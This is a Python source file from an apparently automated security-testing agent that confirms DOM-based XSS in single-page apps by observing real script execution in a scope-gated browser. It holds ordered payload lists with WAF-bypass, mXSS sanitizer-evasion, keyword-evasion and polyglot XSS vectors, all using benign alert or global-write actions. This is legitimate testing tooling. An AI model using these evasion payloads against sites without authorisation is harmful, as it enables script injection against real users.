"""DOM-render XSS oracle (generic, for any client-rendered SPA).

The server-body reflection check (`xss_probe`) cannot see client-rendered XSS:
a SPA writes the payload into the DOM after the HTML arrives, so a body that does
not contain the marker can still execute it. This oracle confirms over the LIVE
page instead.

CONFIRMATION REQUIRES A REAL EXECUTION SIDE-EFFECT, never reflection-in-text.
The classic DOM-XSS false positive is "the marker string is present in the
rendered DOM / a11y tree, therefore it executed" — that is REFLECTION, not
execution (an inert custom element `<xss-MARKER>`, an escaped entity, or plain
text all put the marker in the DOM while running NOTHING). So this oracle never
inspects DOM/HTML/a11y text for the marker. It fires a benign payload that, WHEN
IT EXECUTES, produces an observable side-effect in the page's JS context — it
sets a unique `window` global to a unique token — and then reads that side-effect
back via the browser's `Runtime.evaluate` seam. Reflection cannot set the global,
so reflection can never confirm. This is FP-safe by construction.

The browser is NOT built here. `dom_oracle_fn(url, probe)` is an injected seam
(mirrors `xss_probe`'s `send_fn`): a fake in tests, and in a real run the
browser-backend adapter (`browser_backend.make_dom_oracle`). `probe` is an opaque
execution descriptor `{"global": <js global name>, "expect": <unique token>}`.
The seam navigates a scope-gated browser to `url` and returns a side-effect
report `{"global_set": bool, "console_seen": bool, "dialog_fired": bool}` (any
true channel == executed), or `None` when no backend is available / on error.
`None` always reads as "unknown", never a confirmation.
"""
from __future__ import annotations

import secrets

_EXEC_PREFIX = "__amat_xss_"


def _exec_global(nonce: str) -> str:
    """The unique `window` global the benign payload sets when it executes."""
    return f"{_EXEC_PREFIX}{nonce}__"


# The canonical, benign XSS proof action. `alert(`xss`)` is the universal,
# non-destructive PoC a human hunter fires and a target's own detector / a victim
# recognizes (backtick form matches the standard payload lists). Firing it is an
# EXECUTION side-effect (a real dialog), so it confirms FP-safe via the oracle's
# dialog_fired channel while ALSO tripping a target's client-side solve/victim path.
_ALERT = "alert(`xss`)"


def _exec_payload(gname: str, token: str) -> str:
    """A BENIGN, non-destructive execution-proof payload (the instrumented
    global-set vector — kept as the legacy single-payload accessor).

    It breaks out of an attribute/tag and fires an `onerror` handler that assigns
    a unique token to a unique `window` global — no attack, no DOM/state change,
    no network beyond a 404 on the bogus `src`. An `onerror` handler executes even
    when the markup is injected via `innerHTML` (where a `<script>` element would
    NOT run), which is exactly the client-side SPA sink the server-body reflection
    probe is structurally blind to. The assigned token is read back out-of-band via
    the page's JS context (`Runtime.evaluate`), so confirmation depends on
    EXECUTION, never on the payload text appearing anywhere in the DOM."""
    return f"\"><img src=x onerror=\"window['{gname}']='{token}'\">"


def _exec_payloads(gname: str, token: str) -> list[dict]:
    """The GENERIC, context-matched execution-proof BATTERY (ordered, escalating).

    One fixed payload only ever confirms the ONE context it happens to break out
    of, and never trips a target whose own detector/victim expects the canonical
    vector. This battery instead fires a short, ordered set of STANDARD XSS
    vectors spanning the common client-side sink contexts, each benign:

      - instrumented global-set vectors (img `onerror` / svg `onload`): set a
        unique `window` global to a unique token — the FP-safe readback channel
        that confirms even when the browser suppresses dialogs.
      - canonical `alert(`xss`)` vectors across contexts (bare iframe
        `javascript:`, attribute-break iframe, svg `onload`, img `onerror`,
        script-context break, reflected `<script>`): the universal benign PoC.
        It fires a real dialog (confirmed FP-safe via the dialog_fired channel)
        AND is the exact standard string a target's own client-side solve path or
        a victim recognizes — so a confirmed finding is also a demonstrated,
        real-world exploit, not just a self-observed side-effect.

    Every entry is non-destructive (an alert or a window-global write; the only
    network traffic is a 404 on a bogus img `src`). Confirmation is ALWAYS by
    execution side-effect, never by the payload text appearing in the DOM — so
    the battery widens COVERAGE without ever loosening the FP guard. The bare
    canonical iframe string is included UNCONTAMINATED so a detector that
    substring-matches it still trips; instrumented twins carry the readback.

    `gname`/`token` are unique per run so a source-echoing `evaluate` can never
    false-confirm. The caller fires these in order and stops at the first
    observed execution (see `xss_dom_check`)."""
    g = gname
    inst = f"window['{g}']='{token}'"   # instrumented readback side-effect
    # iframe `javascript:` URIs execute in the IFRAME's window, not the top
    # document's — so the instrumented write must target `top[...]` (same-origin:
    # a `javascript:` URI inherits the embedding document's origin) or the global
    # lands on the invisible child frame and the top-frame read-back never sees it.
    inst_top = f"top['{g}']='{token}'"
    return [
        # LEAD with the ALERT-FREE instrumented confirmers. They write the robust
        # global-set side-effect WITHOUT opening a dialog, so on a sink that executes
        # they confirm on the FIRST probe and never fire an alert — which matters
        # beyond FP-safety: a `javascript:`/`alert()` payload opens a JS dialog that
        # chrome-devtools-mcp only auto-dismisses when it appears in a tool RESPONSE;
        # a dialog that instead blocks the NEXT tool call from returning is never seen
        # and wedges the session, so every follow-up navigate/evaluate times out — the
        # 2026-11-29 DOM-oracle slow-grind (24 dom-sinks x the battery, all timing
        # out). Trying the non-dialog vectors first sidesteps that for the common
        # case; the alert/detector vectors (kept below for the dialog_fired channel,
        # detector/victim substring-match, and a real-world PoC) follow.
        #
        # iframe-js-global: instrumented twin of the canonical Angular/trustAsHtml
        # innerHTML DOM-XSS vector (the Juice Shop search sink reliably executes the
        # iframe `javascript:` URI). It writes `top[...]` — a `javascript:` URI runs
        # in the CHILD frame's window, so the write must target the top frame the
        # read-back reads — and fires no alert.
        {"label": "iframe-js-global", "payload": f'<iframe src="javascript:{inst_top};void 0">'},
        # pure instrumented global-set marker (no dialog) — for a sink that strips the
        # iframe but runs an img onerror handler; also the original FP-safe fallback
        # for targets that suppress dialogs entirely.
        {"label": "img-onerror-global", "payload": f"\"><img src=x onerror=\"{inst}\">"},
        # canonical SPA innerHTML DOM-XSS — bare, uncontaminated (detector match +
        # dialog_fired channel + real-world PoC).
        {"label": "iframe-js", "payload": f'<iframe src="javascript:{_ALERT}">'},
        # attribute-break then the same canonical iframe
        {"label": "attr-iframe-js", "payload": f'"><iframe src="javascript:{_ALERT}">'},
        # svg onload — instrumented twin (global-set) + alert, runs via innerHTML
        {"label": "svg-onload", "payload": f'"><svg onload="{inst};{_ALERT}">'},
        # img onerror — instrumented twin (global-set) + alert, runs via innerHTML
        {"label": "img-onerror", "payload": f'"><img src=x onerror="{inst};{_ALERT}">'},
        # reflected / script-context break (server-body HTML sink; Video-XSS style)
        {"label": "script-break", "payload": f'</script><script>{_ALERT}</script>'},
        {"label": "reflected-script", "payload": f'"><script>{_ALERT}</script>'},
    ]


def _exec_payloads_waf(gname: str, token: str) -> list[dict]:
    """The WAF-BYPASS escalation tier — fired ONLY after every base vector
    (`_exec_payloads`) rendered without executing, i.e. a filter/sanitizer
    neutered the plain forms. These are the canonical, generic filter evasions
    (no target-specific knowledge): mixed-case tag/handler names (defeats a
    lowercase keyword blocklist), the `/` tag-name / attribute separator
    (defeats a `tag<space>` signature), and an HTML-entity-encoded `javascript:`
    scheme (defeats a literal `javascript:` match). Each stays benign
    (`alert(`xss`)` or the instrumented global write) and is confirmed the same
    FP-safe way (execution side-effect only). Kept short and bounded — each
    entry is another navigation."""
    g = gname
    inst = f"window['{g}']='{token}'"
    inst_top = f"top['{g}']='{token}'"   # iframe js: URI runs in the child frame
    return [
        # LEAD with the ALERT-FREE instrumented entity-encoded twin: the encoded-scheme
        # iframe that reaches the canonical Angular/trustAsHtml sink past a literal-
        # `javascript:` filter, carrying the robust global-set side-effect and firing
        # NO alert — so it confirms on the first probe without opening a dialog that
        # would wedge the chrome-devtools-mcp session (see _exec_payloads' note).
        {"label": "waf-entity-scheme-global",
         "payload": f'<iframe src="javascript&colon;{inst_top};void 0">'},
        # mixed-case img onerror — instrumented twin + alert
        {"label": "waf-case-img", "payload": f'"><ImG sRc=x OnErRoR="{inst};{_ALERT}">'},
        # svg with a `/` separator instead of a space (no-space WAF bypass) + alert
        {"label": "waf-slash-svg", "payload": f'"><svg/onload="{inst};{_ALERT}">'},
        # iframe with a `/` after the tag name + canonical javascript: scheme
        {"label": "waf-slash-iframe", "payload": f'<iframe/src="javascript:{_ALERT}">'},
        # HTML-entity-encoded scheme colon — defeats a literal `javascript:` filter
        {"label": "waf-entity-scheme", "payload": '<iframe src="javascript&colon;alert(`xss`)">'},
        # body/onload page-level breakout (for a full-document reflection sink)
        {"label": "waf-body-onload", "payload": f'"><body onload="{inst};{_ALERT}">'},
    ]


def _exec_payloads_advanced(gname: str, token: str) -> list[dict]:
    """The HIGH-RESISTANCE / ALTERNATIVE-CONTEXT escalation tier — fired ONLY
    after both the base (`_exec_payloads`) and the WAF tier (`_exec_payloads_waf`)
    rendered without executing. These are the generic techniques a hardened,
    real-world target (strict WAF, HTML sanitizer, unusual sink) needs — none of
    them target-specific, all drawn from the standard public corpus (PortSwigger
    XSS cheat sheet, OWASP filter-evasion, DOMPurify mXSS research):

      - OBSCURE auto-firing event handlers that need NO user interaction and are
        routinely missing from WAF signature sets (`onfocus`+`autofocus`,
        `ontoggle` on `<details open>`, SVG `<animate onbegin>`, `onpageshow`,
        media `onloadstart`). A blocklist tuned for `onerror`/`onload` misses them.
      - SVG FOREIGN-CONTENT: the SVG parser is more lenient than the HTML parser,
        so `<svg><script>` and `<set attributeName=...>` run where a plain
        `<script>` is stripped.
      - mXSS / NAMESPACE CONFUSION (the DOMPurify-class sanitizer bypass): a
        MathML/SVG integration-point mutation (`<math><mtext>…<mglyph><style>…`)
        that the serialize→reparse roundtrip turns back into an executing
        `<img onerror>`. This is the only path on a sanitizer-backed target.
      - KEYWORD EVASION: builds the handler action WITHOUT the literal token
        `alert` (string-concat `['al'+'ert']` and regex-`.source` reconstruction),
        defeating a naive keyword blocklist while still calling the benign
        `(`xss`)` PoC.
      - A context-breaking POLYGLOT (single string valid across HTML-attr /
        HTML-text / JS-string / URL contexts), for a sink whose context is unknown
        — the real-target workhorse when you cannot see the reflection.

    Every entry stays benign and is confirmed the SAME FP-safe way — an observed
    EXECUTION side-effect only (the instrumented `window`-global write and/or a
    real `alert(`xss`)` dialog), never reflected text. Each is another navigation,
    so the tier is kept bounded. `gname`/`token` are the same per-run unique pair,
    so the global-set readback can never false-confirm on echoed source."""
    g = gname
    inst = f"window['{g}']='{token}'"
    # keyword-evasion action: no literal "alert" token, still the benign xss PoC
    evade_concat = f"window['al'+'ert'](`xss`)"
    evade_regex = "top[/al/.source+/ert/.source](`xss`)"
    return [
        # autofocus+onfocus — fires with no interaction; onfocus rarely blocklisted
        {"label": "adv-autofocus", "payload": f'"><input autofocus onfocus="{inst};{_ALERT}">'},
        # <details open ontoggle> — ontoggle fires on the auto-open, no interaction
        {"label": "adv-details-toggle", "payload": f'"><details open ontoggle="{inst};{_ALERT}">'},
        # SVG <animate onbegin> — begins immediately on parse (SVG timing)
        {"label": "adv-svg-animate", "payload": f'"><svg><animate onbegin="{inst};{_ALERT}" attributeName=x dur=1s>'},
        # body/document onpageshow — full-document reflection sink, fires on show
        {"label": "adv-onpageshow", "payload": f'"><body onpageshow="{inst};{_ALERT}">'},
        # SVG foreign-content <script> — runs where the HTML parser strips <script>
        {"label": "adv-svg-script", "payload": f'"><svg><script>{inst};{_ALERT}</script></svg>'},
        # mXSS namespace confusion (DOMPurify-class): mutates back to <img onerror>
        {"label": "adv-mxss-mglyph",
         "payload": f'<math><mtext><table><mglyph><style><img src=x onerror="{inst};{_ALERT}"></style></mglyph></table></mtext></math>'},
        # keyword-evasion: build "alert" via string concat (no literal token)
        {"label": "adv-evade-concat", "payload": f'"><img src=x onerror="{inst};{evade_concat}">'},
        # keyword-evasion: reconstruct via regex .source on top[]
        {"label": "adv-evade-regex", "payload": f'"><svg onload="{inst};{evade_regex}">'},
        # context-breaking polyglot (HTML-attr / HTML-text / JS-string / URL) —
        # for a sink whose reflection context is unknown on a real target
        {"label": "adv-polyglot",
         "payload": "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert(`xss`) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(`xss`)//>\\x3e"},
    ]


def _executed(snap: dict) -> bool:
    """Any observed EXECUTION side-effect -> executed. Deliberately reads ONLY the
    side-effect channels (global set / console nonce / real dialog). It never looks
    at reflected text — reflection is not execution."""
    return bool(snap.get("global_set") or snap.get("console_seen")
                or snap.get("dialog_fired"))


def dom_marker_executed(url: str, probe, *, dom_oracle_fn=None) -> bool | None:
    """Did the benign payload EXECUTE in the live page at `url`?

    `probe` is the opaque execution descriptor forwarded to the backend.
    `True`  — an execution side-effect was observed via CDP (the global holds the
              expected token, a console nonce landed, or a real dialog fired).
    `False` — the page loaded but NO execution side-effect was observed (reflected
              text alone is NOT execution and is never inspected here).
    `None`  — no backend / error (`dom_oracle_fn` missing or returned None):
              UNKNOWN, never a false confirm.
    Never raises."""
    if dom_oracle_fn is None:
        return None
    try:
        snap = dom_oracle_fn(url, probe)
    except Exception:
        return None
    if not isinstance(snap, dict):
        return None
    return _executed(snap)


def skip_reason(cand: dict, *, dom_oracle_fn) -> str | None:
    """Why xss_dom_check will not run for this candidate, or None if it will.
    Attributable, same reasoning as xss_probe.skip_reason — a silent skip reads
    the same whether no XSS candidate ever arrived, there is no browser backend,
    or injection-point extraction is broken (which is exactly how xss_probe and
    impact_validation stayed dark before they got this telemetry)."""
    # Injection-point extraction is shared with the server-body probe — a DOM-XSS
    # lead is injected at the same place (a query key or an unresolved path
    # template), just confirmed by live EXECUTION instead of the raw body.
    from amaterasu.agent.xss_probe import _injection_point, _is_xss
    if dom_oracle_fn is None:
        return "no_backend"
    if not _is_xss(cand.get("vuln_class")):
        return "not_xss"
    url = str(cand.get("url") or cand.get("endpoint") or "").strip()
    if not url:
        return "no_url"
    if _injection_point(url, cand.get("param")) is None:
        return "no_injection_point"
    return None


def xss_dom_check(cand: dict, *, scope_gate, dom_oracle_fn) -> dict | None:
    """Live-execution confirmation for a client-side / SPA XSS candidate.

    Mirrors `xss_probe.xss_check`, but confirms by OBSERVED EXECUTION in a real
    browser instead of server-body reflection — the only path that can confirm a
    client-rendered XSS the server-body oracle is blind to (the payload lands in
    the DOM after the HTML arrives, so a body missing the marker can still run it).
    Fires ONE benign, non-destructive execution-proof payload (an `onerror` that
    sets a unique `window` global to a unique token — no attack, no state change)
    and navigates a scope-gated browser to it, then reads the side-effect back.

    Scope is enforced HERE, fail-closed, BEFORE the oracle ever drives the
    browser — an out-of-scope URL returns None and nothing is navigated.

    Returns:
      {"ran": True, "executed": bool, "marker": str, "probe_url": str}
    or None when it could not run (not XSS, no injection point, out-of-scope, no
    backend, or the oracle returned UNKNOWN) — the caller falls back to the other
    evidence / pure-LLM validate rather than injecting a misleading signal.
    `executed=True` is strong evidence; it NEVER auto-confirms — the 7-Q gate
    still owns promote. Never raises."""
    from amaterasu.agent.xss_probe import _injection_point, _is_xss, _probe_url
    try:
        if dom_oracle_fn is None:
            return None
        if not _is_xss(cand.get("vuln_class")):
            return None
        url = str(cand.get("url") or cand.get("endpoint") or "").strip()
        point = _injection_point(url, cand.get("param"))
        if not url or point is None:
            return None
        # Fail-closed scope gate BEFORE building/navigating anything.
        if not scope_gate.allows(url):
            return None
        kind, key = point
        nonce = secrets.token_hex(8)
        token = secrets.token_hex(8)        # read-back sentinel; NOT in the probe
        gname = _exec_global(nonce)         # readback expr, so a source-echoing
        # evaluate can never false-confirm. One unique (gname, token) for the whole
        # battery — every instrumented vector writes the same global, read back once.
        probe = {"global": gname, "expect": token}
        # Base vectors first, then the WAF-bypass tier, then the high-resistance /
        # alternative-context tier — each appended so it is only ever reached AFTER
        # every earlier vector rendered-without-executing (the loop stops at the
        # first execution). Escalation is implicit in the ordering.
        battery = (_exec_payloads(gname, token)
                   + _exec_payloads_waf(gname, token)
                   + _exec_payloads_advanced(gname, token))
        attempts = 0
        last_probe_url = ""
        for entry in battery:
            probe_url = _probe_url(url, kind, key, entry["payload"])
            # Re-gate every fully-built probe URL (defense in depth — a crafted
            # param value must never smuggle the navigation off an in-scope host).
            if not scope_gate.allows(probe_url):
                continue
            attempts += 1
            last_probe_url = probe_url
            verdict = dom_marker_executed(probe_url, probe, dom_oracle_fn=dom_oracle_fn)
            if verdict is None:
                # backend UNKNOWN (no browser / error) — never a confirmation, and
                # no point firing the rest of the battery at a dead backend.
                return None if attempts == 1 else {
                    "ran": True, "executed": False, "marker": nonce,
                    "probe_url": last_probe_url, "payload_label": None,
                    "attempts": attempts - 1}
            if verdict:
                # First vector to EXECUTE wins — stop, report which one.
                return {"ran": True, "executed": True, "marker": nonce,
                        "probe_url": probe_url, "payload_label": entry["label"],
                        "attempts": attempts}
        # Whole battery rendered but nothing executed (or every URL was out of
        # scope). Ran, but not confirmed — reflection alone never confirms.
        if attempts == 0:
            return None
        return {"ran": True, "executed": False, "marker": nonce,
                "probe_url": last_probe_url, "payload_label": None,
                "attempts": attempts}
    except Exception:
        return None
